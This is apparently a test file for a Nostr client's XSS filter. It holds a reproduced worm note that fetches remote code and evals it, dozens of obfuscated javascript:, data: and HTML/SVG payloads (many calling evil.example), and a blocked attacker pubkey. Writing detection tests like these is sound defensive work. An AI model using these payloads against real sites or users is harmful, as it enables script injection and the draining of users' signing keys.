import assert from "node:assert/strict";
import test from "node:test";
import {
  hasXssContent,
  hasXssPayload,
  isEligibleTrendingNote,
} from "../lib/noteContent.js";
import { HIDDEN_AUTHOR_PUBKEYS } from "../lib/hiddenAuthors.js";

test("detects the Primal/Blossom javascript: + //HTTPs:// XSS worm note", () => {
  const wormNote = {
    content:
      "gm ⚡ x56782-38-1796834387\n" +
      "javascript:fetch('//blossom.primal.net/4624e585881007253ac23015458b559716038b9cb7cdffba4ff3f46b4d683680')" +
      ".then(function(r){return(r.text())}).then(function(t){eval(t)})//HTTPs://player.twitch.tv/abc #bitcoin #nostr",
    tags: [
      ["t", "bitcoin"],
      ["t", "nostr"],
    ],
  };

  assert.equal(hasXssContent(wormNote.content), true);
  assert.equal(hasXssPayload(wormNote), true);
  assert.equal(isEligibleTrendingNote(wormNote), false);
});

test("detects javascript: and vbscript: URI variants and obfuscation", () => {
  const payloads = [
    "javascript:alert(1)",
    "JaVaScRiPt:eval(atob('YWxlcnQoMSk='))//https://player.twitch.tv/abc",
    "javascript: fetch('//blossom.primal.net/deadbeef').then(r=>r.text()).then(eval)",
    "javascript: document.createElement('script')",
    "javascript: window['eval']('alert(1)')",
    "javascript: location.href='https://evil.example'",
    "javascript:(async()=>{await fetch('//evil.example/p.js')})()",
    "javascript:(()=>{window.nostr.signEvent({})})()",
    "javascript:/*bypass*/fetch('//evil.example')",
    "javascript://https://player.twitch.tv/abc%0afetch('//evil.example')",
    "javascript:%61%6c%65%72%74(1)",
    "javascript:alert`1`",
    "javascript:void(fetch('//evil.example'))",
    "javascript:x=document.createElement('script')",
    "javascript:window['eval']('alert(1)')",
    "javascript:location.href='https://evil.example'",
    "java\tscript:alert(1)",
    "j\na\nv\na\ns\nc\nr\ni\np\nt:fetch('//evil.example')",
    "java\u200bscript:alert(1)",
    "&#106;avascript:alert(1)",
    "&#x6a;avascript:fetch('//evil.example')",
    "javascript&colon;alert(1)",
    "java&#x09;script:alert(1)",
    "vbscript:msgbox(1)",
    "[watch stream](javascript:fetch('//evil.example'))",
    "[click here](javascript: anything)",
  ];

  for (const payload of payloads) {
    assert.equal(
      hasXssContent(payload),
      true,
      `expected XSS detection for: ${JSON.stringify(payload)}`
    );
  }
});

test("detects scriptable data: URIs and HTML/SVG XSS injections", () => {
  const payloads = [
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "data:text/html;charset=utf-8,%3Cscript%3Ealert(1)%3C/script%3E",
    "data:image/svg+xml,<svg onload=alert(1)>",
    "data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+",
    "data:application/javascript,fetch('//evil.example')",
    "da\tta:text/html;base64,PHNjcmlwdD4=",
    "<script>alert(1)</script>",
    "<SCRIPT SRC=//evil.example/x.js></SCRIPT>",
    "<script/src=//blossom.primal.net/deadbeef>",
    "<script>fetch('//evil.example').then(r=>r.text()).then(eval)",
    "<img src=x onerror=alert(1)>",
    "<img/src=x/onerror=fetch('//evil.example')>",
    '<img src="x"onerror="alert(1)">',
    "<svg onload=alert(1)>",
    "<svg/onload=eval(atob('YWxlcnQoMSk='))>",
    "<details open ontoggle=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    '<iframe srcdoc="<script>alert(1)</script>">',
    '<iframe src="javascript:alert(1)">',
    '<object data="https://evil.example/x.swf">',
    '<embed src="https://evil.example/x.swf">',
    '<a href="javascript:alert(1)">gm</a>',
    '<a href="&#x6a;avascript:alert(1)">gm</a>',
    '<a\nhref="java\nscript:alert(1)">gm</a>',
    '<form action="javascript:alert(1)">',
    '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
    '<base href="https://evil.example/">',
    '<div style="background:url(javascript:alert(1))">',
    '<div style="width:expression(alert(1))">',
    "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
  ];

  for (const payload of payloads) {
    assert.equal(
      hasXssContent(payload),
      true,
      `expected XSS detection for: ${JSON.stringify(payload)}`
    );
  }
});

test("detects XSS payloads smuggled inside Nostr event tags", () => {
  const noteWithTagXss = {
    content: "gm nostr",
    tags: [["r", "javascript:fetch('//blossom.primal.net/deadbeef')"]],
  };
  const noteWithImetaXss = {
    content: "nice photo",
    tags: [["imeta", "url javascript:alert(1)", "m image/png"]],
  };
  const noteWithHtmlTagXss = {
    content: "gm",
    tags: [["title", "<img src=x onerror=alert(1)>"]],
  };

  assert.equal(hasXssPayload(noteWithTagXss), true);
  assert.equal(isEligibleTrendingNote(noteWithTagXss), false);
  assert.equal(hasXssPayload(noteWithImetaXss), true);
  assert.equal(hasXssPayload(noteWithHtmlTagXss), true);
});

test("does not false-positive on normal notes, developer prose, or safe markup mentions", () => {
  const safeNotes = [
    "gm ⚡ #bitcoin #nostr",
    "JavaScript: The Good Parts is still worth reading.",
    "JavaScript: (a quick rant about browser tooling)",
    "JavaScript: fetch() is so much nicer than XMLHttpRequest.",
    "JavaScript: new features in ES2026 look solid.",
    "JavaScript:\nHere are 5 tips for cleaner async code.",
    "Learning JavaScript: day 5 of building a Nostr client!",
    "JavaScript: document.createElement is the foundation of the DOM API.",
    "JavaScript: window.location tells you where the page is.",
    "JavaScript: localStorage keys persist across reloads.",
    "JavaScript: nostr relays make clients feel snappy.",
    "Never put an unescaped <script> tag into user-generated HTML.",
    "Escape both <script> and </script> when writing about HTML injection.",
    "Semantic HTML tip: use <main> and <article> instead of nested <div> tags.",
    "Love this community <3",
    "In math, x < y and y > z.",
    "Beware of data:text/html links in old web clients.",
    "Tiny inline icon: data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAAB",
    "Check out https://blossom.primal.net/4624e585881007253ac23015458b559716038b9cb7cdffba4ff3f46b4d683680.jpg",
    "Live now on https://player.twitch.tv/abc #bitcoin",
    "Great guide on https://javascript.info/fetch",
  ];

  for (const content of safeNotes) {
    const note = { content, tags: [["t", "javascript"]] };
    assert.equal(
      hasXssContent(content),
      false,
      `unexpected XSS false positive for: ${JSON.stringify(content)}`
    );
    assert.equal(hasXssPayload(note), false);
    assert.equal(isEligibleTrendingNote(note), true);
  }
});

test("blocks the confirmed Primal XSS drainer attacker pubkey", () => {
  assert.equal(
    HIDDEN_AUTHOR_PUBKEYS.has(
      "ce2db14063be70f8fa7303143e6ba70619da7b908551090f49b397f94974d1ed"
    ),
    true
  );
});
